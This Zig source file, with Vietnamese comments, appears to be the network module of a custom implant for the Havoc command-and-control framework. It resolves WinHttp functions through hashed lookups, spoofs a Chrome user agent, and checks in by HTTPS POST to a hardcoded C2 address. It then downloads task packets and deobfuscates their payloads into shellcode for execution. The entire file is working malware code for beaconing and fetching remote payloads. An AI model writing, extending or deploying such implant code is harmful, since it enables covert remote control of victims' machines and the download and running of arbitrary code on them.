const std = @import("std");
const root = @import("../root.zig");
const common = root.common;
const api = root.api;
const tasking = root.core.tasking;
const storage = root.storage;
const dbg = common.dbg;

// ===================================================================
// WinHttp Definitions & Prototypes
// ===================================================================
const HINTERNET = ?*anyopaque;
const WINHTTP_ACCESS_TYPE_DEFAULT_PROXY = 0;
const WINHTTP_FLAG_SECURE = 0x00800000;

const WINHTTP_OPEN = *const fn (?[*:0]const u16, u32, ?[*:0]const u16, ?[*:0]const u16, u32) callconv(common.WINAPI) HINTERNET;
const WINHTTP_CONNECT = *const fn (HINTERNET, [*:0]const u16, u16, u32) callconv(common.WINAPI) HINTERNET;
const WINHTTP_OPEN_REQUEST = *const fn (HINTERNET, ?[*:0]const u16, ?[*:0]const u16, ?[*:0]const u16, ?[*:0]const u16, ?[*]?[*:0]const u16, u32) callconv(common.WINAPI) HINTERNET;
const WINHTTP_SEND_REQUEST = *const fn (HINTERNET, ?[*:0]const u16, u32, ?*const anyopaque, u32, u32, usize) callconv(common.WINAPI) i32;
const WINHTTP_RECEIVE_RESPONSE = *const fn (HINTERNET, ?*anyopaque) callconv(common.WINAPI) i32;
const WINHTTP_QUERY_DATA_AVAILABLE = *const fn (HINTERNET, ?*u32) callconv(common.WINAPI) i32;
const WINHTTP_READ_DATA = *const fn (HINTERNET, *anyopaque, u32, *u32) callconv(common.WINAPI) i32;
const WINHTTP_CLOSE_HANDLE = *const fn (HINTERNET) callconv(common.WINAPI) i32;

// C2 Configuration (Havoc Teamserver in WSL)
const C2_HOST = std.unicode.utf8ToUtf16LeStringLiteral("172.29.49.190");
const C2_PORT = 443; // Thường dùng 443 cho HTTPS
const C2_PATH = std.unicode.utf8ToUtf16LeStringLiteral("/api/v1/checkin");
const USER_AGENT = u16_ua: {
    @setEvalBranchQuota(5000);
    break :u16_ua std.unicode.utf8ToUtf16LeStringLiteral("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36");
};

pub fn sendHavocRequest(allocator: std.mem.Allocator, packet: []const u8) !?[]u8 {
    dbg("Sending Havoc request ({d} bytes)...", .{packet.len});

    // 1. Resolve APIs (Reuse logic from FetchTask but for POST)
    const pOpen: WINHTTP_OPEN = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPOPEN) orelse return null);
    const pConnect: WINHTTP_CONNECT = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPCONNECT) orelse return null);
    const pOpenReq: WINHTTP_OPEN_REQUEST = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPOPENREQUEST) orelse return null);
    const pSendReq: WINHTTP_SEND_REQUEST = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPSENDREQUEST) orelse return null);
    const pRecvRes: WINHTTP_RECEIVE_RESPONSE = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPRECEIVERESPONSE) orelse return null);
    const pQueryData: WINHTTP_QUERY_DATA_AVAILABLE = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPQUERYDATAAVAILABLE) orelse return null);
    const pReadData: WINHTTP_READ_DATA = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPREADDATA) orelse return null);
    const pClose: WINHTTP_CLOSE_HANDLE = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPCLOSEHANDLE) orelse return null);

    const hSession = pOpen(USER_AGENT, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null, null, 0) orelse return null;
    defer _ = pClose(hSession);

    const hConnect = pConnect(hSession, C2_HOST, C2_PORT, 0) orelse return null;
    defer _ = pClose(hConnect);

    // Havoc yêu cầu POST cho mọi giao tiếp
    const method = std.unicode.utf8ToUtf16LeStringLiteral("POST");
    const hRequest = pOpenReq(hConnect, method, C2_PATH, null, null, null, WINHTTP_FLAG_SECURE) orelse return null;
    defer _ = pClose(hRequest);

    // Gửi dữ liệu binary
    if (pSendReq(hRequest, null, 0, @ptrCast(packet.ptr), @as(u32, @intCast(packet.len)), @as(u32, @intCast(packet.len)), 0) == 0) {
        dbg("WinHttpSendRequest failed", .{});
        return null;
    }

    if (pRecvRes(hRequest, null) == 0) return null;

    // Đọc phản hồi từ Server
    var response_data = std.ArrayList(u8).empty;
    errdefer response_data.deinit(allocator);

    var dwSize: u32 = 0;
    while (pQueryData(hRequest, &dwSize) != 0 and dwSize > 0) {
        const buffer = try allocator.alloc(u8, dwSize);
        defer allocator.free(buffer);
        var dwDownloaded: u32 = 0;
        if (pReadData(hRequest, @ptrCast(buffer.ptr), dwSize, &dwDownloaded) != 0) {
            try response_data.appendSlice(allocator, buffer[0..dwDownloaded]);
        }
        if (dwDownloaded == 0) break;
    }

    return if (response_data.items.len > 0) try response_data.toOwnedSlice(allocator) else null;
}

pub fn FetchTask(allocator: std.mem.Allocator) !?tasking.TaskPacket {
    dbg("Initiating WinHttp connection to C2...", .{});

    // 1. Resolve APIs
    const pOpen: WINHTTP_OPEN = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPOPEN) orelse return null);
    const pConnect: WINHTTP_CONNECT = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPCONNECT) orelse return null);
    const pOpenReq: WINHTTP_OPEN_REQUEST = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPOPENREQUEST) orelse return null);
    const pSendReq: WINHTTP_SEND_REQUEST = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPSENDREQUEST) orelse return null);
    const pRecvRes: WINHTTP_RECEIVE_RESPONSE = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPRECEIVERESPONSE) orelse return null);
    const pQueryData: WINHTTP_QUERY_DATA_AVAILABLE = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPQUERYDATAAVAILABLE) orelse return null);
    const pReadData: WINHTTP_READ_DATA = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPREADDATA) orelse return null);
    const pClose: WINHTTP_CLOSE_HANDLE = @ptrCast(api.resolver.resolveAPI(api.resolver.H_WINHTTP, api.resolver.H_WINHTTPCLOSEHANDLE) orelse return null);

    // 2. Open Session
    const hSession = pOpen(USER_AGENT, WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, null, null, 0) orelse return null;
    defer _ = pClose(hSession);

    // 3. Connect to Host
    const hConnect = pConnect(hSession, C2_HOST, C2_PORT, 0) orelse return null;
    defer _ = pClose(hConnect);

    // 4. Open Request (HTTPS)
    const hRequest = pOpenReq(hConnect, null, C2_PATH, null, null, null, WINHTTP_FLAG_SECURE) orelse return null;
    defer _ = pClose(hRequest);

    // 5. Send Request
    if (pSendReq(hRequest, null, 0, null, 0, 0, 0) == 0) return null;

    // 6. Receive Response
    if (pRecvRes(hRequest, null) == 0) return null;

    // 7. Read Data into Buffer
    var response_data = std.ArrayList(u8).empty;
    defer response_data.deinit(allocator);

    var dwSize: u32 = 0;
    while (pQueryData(hRequest, &dwSize) != 0 and dwSize > 0) {
        const buffer = try allocator.alloc(u8, dwSize);
        defer allocator.free(buffer);
        
        var dwDownloaded: u32 = 0;
        if (pReadData(hRequest, @ptrCast(buffer.ptr), dwSize, &dwDownloaded) != 0) {
            try response_data.appendSlice(allocator, buffer[0..dwDownloaded]);
        }
        if (dwDownloaded == 0) break;
    }

    if (response_data.items.len == 0) {
        dbg("C2 returned empty task.", .{});
        return null;
    }

    dbg("Successfully fetched {d} bytes from C2.", .{response_data.items.len});

    // 8. Tách Header Task ID và Giải mã Payload (Giả lập logic tasking)
    // Cấu trúc gói tin: [1 byte TaskID][N bytes Obfuscated Data]
    const full_data = try response_data.toOwnedSlice(allocator);
    const task_id_byte = full_data[0];
    const task_id = @as(tasking.TaskId, @enumFromInt(task_id_byte));
    const encrypted_payload = full_data[1..];

    // Cấp phát bộ nhớ cho shellcode sạch
    const shellcode_len = encrypted_payload.len / 9; // Giả sử dùng Jigsaw
    const clean_shellcode = try allocator.alloc(u8, shellcode_len);

    try storage.crypto.processPayload(allocator, encrypted_payload, clean_shellcode);
    
    // Cleanup full_data sau khi đã có shellcode sạch
    allocator.free(full_data);

    return tasking.TaskPacket{
        .task_id = task_id,
        .args = clean_shellcode,
    };
}
